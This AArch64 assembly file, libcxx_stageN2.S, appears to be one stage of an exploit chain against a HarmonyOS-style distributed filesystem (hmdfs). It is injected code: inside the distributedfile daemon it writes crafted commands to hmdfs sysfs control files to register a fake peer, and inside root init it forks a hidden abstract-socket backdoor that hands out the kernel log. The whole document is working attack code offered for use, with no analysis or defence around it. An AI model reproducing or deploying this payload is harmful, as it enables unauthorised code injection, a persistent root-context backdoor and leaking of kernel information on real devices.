/*
 * libcxx_stageN2.S — hmdfs 伪 peer 注入器（exe 门控，线程无关）+ init kmsg 服务器
 *
 * 分流：
 *   /proc/self/exe 偏移 12 起 == "distributedf"  -> 注入器（daemon 任意线程）
 *   comm == "init" && uid0 && tid1               -> 精简服务器 @dfks（0x46 内核日志）
 *   其它                                          -> 立即返回
 */

    .arch armv8-a

    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy

    .data

libcxx_data:
    .equ STK, 128
    .equ FRAME, 2048

    .align 4

p_comm:
    .asciz "/proc/self/comm"
    .balign 4
p_exe:
    .asciz "/proc/self/exe"
    .balign 4
c_init:
    .ascii "init"
    .balign 4
c_daem:
    .ascii "distributedf"
    .balign 4
p_excl:
    .asciz "/dev/.dfex"
    .balign 4

p_sock1:
    .asciz "/sys/fs/hmdfs/16845345021404260093/cmd"
p_sock2:
    .asciz "/sys/fs/hmdfs/16845345023375676992/cmd"
p_sock3:
    .asciz "/sys/fs/hmdfs/14998924782874330279/cmd"
    .balign 4
sock_paths:
    .int p_sock1 - sock_paths, p_sock2 - sock_paths, p_sock3 - sock_paths
    .balign 4
c_cid:
    .ascii "networkStorage\0\0"
    .balign 4

/* ================================================================== */
/* init 服务器：0x46 syslog(READ_ALL)                                  */
/* ================================================================== */
    .balign 4
serv:
    sub     sp, sp, #FRAME

    mov     x0, #1
    mov     x1, #1
    mov     x2, xzr
    mov     x8, #SYS_socket
    svc     0
    tbnz    x0, #63, s_exit
    mov     x19, x0

    movq    x9, 0x00736b6664000001
    str     x9, [sp, #1024]

    mov     x0, x19
    add     x1, sp, #1024
    mov     x2, #7
    mov     x8, #SYS_bind
    svc     0
    tbnz    x0, #63, s_exit

    mov     x0, x19
    mov     x1, #8
    mov     x8, #SYS_listen
    svc     0

s_loop:
    mov     x0, x19
    mov     x1, xzr
    mov     x2, xzr
    mov     x8, #SYS_accept
    svc     0
    tbnz    x0, #63, s_loop
    mov     x20, x0

    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbz     x0, s_child
    tbnz    x0, #63, s_loop

    mov     x0, x20
    mov     x8, #SYS_close
    svc     0
    b       s_loop

s_child:
    mov     x0, x20
    mov     x1, #0
    mov     x2, xzr
    mov     x8, #SYS_dup3
    svc     0
    mov     x0, x20
    mov     x1, #1
    mov     x2, xzr
    mov     x8, #SYS_dup3
    svc     0
    mov     x0, x20
    mov     x1, #2
    mov     x2, xzr
    mov     x8, #SYS_dup3
    svc     0

    mov     x0, #0
    mov     x1, sp
    mov     x2, #1
    mov     x8, #SYS_read
    svc     0
    cmp     x0, #1
    b.lt    s_exit
    ldrb    w21, [sp]

    cmp     w21, #0x46
    b.eq    s_kmsg
    b       s_exit

s_kmsg:
    mov     x0, #3
    add     x1, sp, #256
    movl    x2, 1700
    mov     x8, #116
    svc     0
    cmp     x0, #0
    b.le    s_exit
    mov     x21, x0
    mov     x0, #1
    add     x1, sp, #256
    mov     x2, x21
    mov     x8, #SYS_write
    svc     0

s_exit:
    mov     x0, xzr
    mov     x8, #SYS_exit
    svc     0

/* ================================================================== */
/* 注入器                                                              */
/* ================================================================== */
    .balign 4
inj:
    sub     sp, sp, #FRAME

    mov     x0, #1
    mov     x1, #1
    mov     x2, xzr
    mov     x8, #SYS_socket
    svc     0
    tbnz    x0, #63, inj_out
    mov     x19, x0

    movq    x9, 0x006e696664000001
    str     x9, [sp, #1024]

    mov     x0, x19
    add     x1, sp, #1024
    mov     x2, #7
    mov     x8, #SYS_bind
    svc     0
    cbz     x0, inj_go

    mov     x0, x19
    mov     x8, #SYS_close
    svc     0
    b       inj_out

inj_go:
    mov     x0, #1
    mov     x1, #1
    mov     x2, xzr
    add     x3, sp, #64
    mov     x8, #199
    svc     0
    tbnz    x0, #63, inj_out

    stp     xzr, xzr, [sp, #128]
    stp     xzr, xzr, [sp, #144]
    stp     xzr, xzr, [sp, #160]
    stp     xzr, xzr, [sp, #176]
    stp     xzr, xzr, [sp, #192]
    stp     xzr, xzr, [sp, #208]
    stp     xzr, xzr, [sp, #224]
    stp     xzr, xzr, [sp, #240]

    mov     w9, #1
    str     w9, [sp, #128]
    ldr     w9, [sp, #64]
    str     w9, [sp, #132]
    mov     w9, #0x40
    strb    w9, [sp, #148]

    adr     x10, c_cid
    ldp     x9, x11, [x10]
    stp     x9, x11, [sp, #184]   /* was #182 (unaligned, illegal on AArch64) */

    mov     x23, xzr
inj_try:
    adr     x10, sock_paths
    ldr     w9, [x10, x23, lsl #2]
    add     x1, x10, w9, sxtw

    mov     x0, #-100
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbz     w0, #31, inj_wrote

    add     x23, x23, #1
    cmp     x23, #3
    b.lo    inj_try
    b       inj_out

inj_wrote:
    mov     x19, x0
    mov     x0, x19
    add     x1, sp, #128
    movl    x2, 126
    mov     x8, #SYS_write
    svc     0
    mov     x0, x19
    mov     x8, #SYS_close
    svc     0

    ldr     w9, [sp, #68]
    str     w9, [sp, #400]
    mov     w9, #1
    strh    w9, [sp, #404]
    strh    wzr, [sp, #406]

    add     x0, sp, #400
    mov     x1, #1
    mov     x2, #500
    mov     x8, #7
    svc     0
    cmp     x0, #0
    b.le    inj_syn

    ldr     w0, [sp, #68]
    add     x1, sp, #512
    mov     x2, #128
    mov     x8, #SYS_read
    svc     0
    cmp     x0, #2
    b.lt    inj_syn

    mov     x21, x0
    mov     w9, #0x40
    strb    w9, [sp, #513]
    ldr     w0, [sp, #68]
    add     x1, sp, #512
    mov     x2, x21
    mov     x8, #SYS_write
    svc     0
    b       inj_out

inj_syn:
    // stp xzr, xzr, [sp, #512] is illegal (offset must be <=504 and 8-aligned).
    // Clear the same 16 bytes with two scalar stores instead.
    str     xzr, [sp, #512]
    str     xzr, [sp, #520]
    str     wzr, [sp, #528]
    mov     w9, #0xF7
    strb    w9, [sp, #512]
    mov     w9, #0x40
    strb    w9, [sp, #513]
    mov     w9, #1
    strb    w9, [sp, #514]
    strb    w9, [sp, #515]
    mov     w9, #20
    str     w9, [sp, #516]
    ldr     w0, [sp, #68]
    add     x1, sp, #512
    mov     x2, #20
    mov     x8, #SYS_write
    svc     0

inj_out:
    add     sp, sp, #FRAME
    b       out

/* ================================================================== */
/* 入口                                                                */
/* ================================================================== */
    .balign 4
libcxx_start:
    stp     x0, x1, [sp, #-16]!
    stp     x2, x3, [sp, #-16]!
    stp     x4, x5, [sp, #-16]!
    stp     x6, x7, [sp, #-16]!
    stp     x8, x9, [sp, #-16]!
    stp     x19, x20, [sp, #-16]!
    stp     x21, x22, [sp, #-16]!
    stp     x29, x30, [sp, #-16]!

    sub     sp, sp, #STK

    mov     x0, #-100
    adr     x1, p_exe
    mov     x2, sp
    mov     x3, #63
    mov     x8, #SYS_readlinkat
    svc     0
    cmp     x0, #24
    b.lt    chk_init

    adr     x1, c_daem
    ldr     w22, [x1]
    ldr     w21, [sp, #12]
    cmp     w21, w22
    b.ne    chk_init
    ldr     w22, [x1, #4]
    ldr     w21, [sp, #16]
    cmp     w21, w22
    b.ne    chk_init
    ldr     w22, [x1, #8]
    ldr     w21, [sp, #20]
    cmp     w21, w22
    b.ne    chk_init
    b       inj

chk_init:
    mov     x0, #-100
    adr     x1, p_comm
    mov     x2, xzr
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, out
    mov     x19, x0
    mov     x0, x19
    add     x1, sp, #64
    mov     x2, #16
    mov     x8, #SYS_read
    svc     0
    mov     x20, x0
    mov     x0, x19
    mov     x8, #SYS_close
    svc     0
    cmp     x20, #4
    b.lt    out

    ldr     w21, [sp, #64]
    adr     x1, c_init
    ldr     w22, [x1]
    cmp     w21, w22
    b.ne    out

    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, out
    mov     x8, SYS_gettid
    svc     0
    cmp     w0, #1
    bne     out

    mov     x0, #-100
    adr     x1, p_excl
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC|O_WRONLY)
    movl    x3, (0600)
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, out
    mov     x19, x0

    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbz     x0, serv
    tbnz    x0, #63, out
    b       out

out:
    add     sp, sp, #STK
    ldp     x29, x30, [sp], #16
    ldp     x21, x22, [sp], #16
    ldp     x19, x20, [sp], #16
    ldp     x8, x9, [sp], #16
    ldp     x6, x7, [sp], #16
    ldp     x4, x5, [sp], #16
    ldp     x2, x3, [sp], #16
    ldp     x0, x1, [sp], #16

libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
    .balign 4
ko_target_pad:
    .balign 4
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .int ko_target_pad - libcxx_data
